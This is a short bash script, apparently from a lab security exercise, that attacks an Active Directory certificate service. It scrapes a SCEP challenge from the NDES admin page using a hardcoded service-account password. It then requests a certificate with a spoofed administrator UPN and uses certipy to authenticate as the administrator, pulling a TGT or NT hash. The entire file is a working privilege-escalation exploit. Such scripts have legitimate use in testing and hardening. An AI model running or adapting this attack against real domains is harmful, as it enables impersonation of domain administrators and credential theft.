#!/usr/bin/env bash
# h16-enroll.sh - one SCEP enrollment attempt with a spoofed administrator UPN.
#   h16-enroll.sh <tag>
# Needs a fresh challenge each run; the challenge page is read as svc-ndes.
set -uo pipefail
TAG="${1:-run}"
cd "$HOME/w3b11/h16" || exit 1
CH=$(curl -s --ntlm -u 'LAB\svc-ndes:P@ssw0rd-svc' \
      'http://10.0.0.12/certsrv/mscep_admin/' -o admin.html && \
     python3 - <<'PY'
import re, html
raw = open('admin.html', 'rb').read()
s = raw.decode('utf-16', 'ignore')
t = re.sub('<[^>]+>', ' ', s); t = html.unescape(t)
m = re.search(r'challenge password is:\s*([0-9A-Fa-f]{8,})', t)
print(m.group(1) if m else '')
PY
)
echo "challenge=$CH"
if [ -z "$CH" ]; then echo 'no challenge'; exit 2; fi
./venv/bin/scepreq -u http://10.0.0.12/certsrv/mscep/mscep.dll \
  -s "CN=hardening-$TAG" -p "$CH" --upn administrator@lab.local \
  --output-cert "$TAG.crt" --output-key "$TAG.key" --output-csr "$TAG.csr" 2>&1 | tail -4
if [ -f "$TAG.crt" ]; then
  openssl x509 -in "$TAG.crt" -noout -subject -ext subjectAltName 2>&1
  openssl pkcs12 -export -out "$TAG.pfx" -inkey "$TAG.key" -in "$TAG.crt" -passout pass: 2>/dev/null
  certipy auth -pfx "$TAG.pfx" -dc-ip 10.0.0.10 -ns 10.0.0.10 2>&1 | grep -E 'Got TGT|Got hash|SessionError|error' | head -3
else
  echo 'no certificate issued'
fi
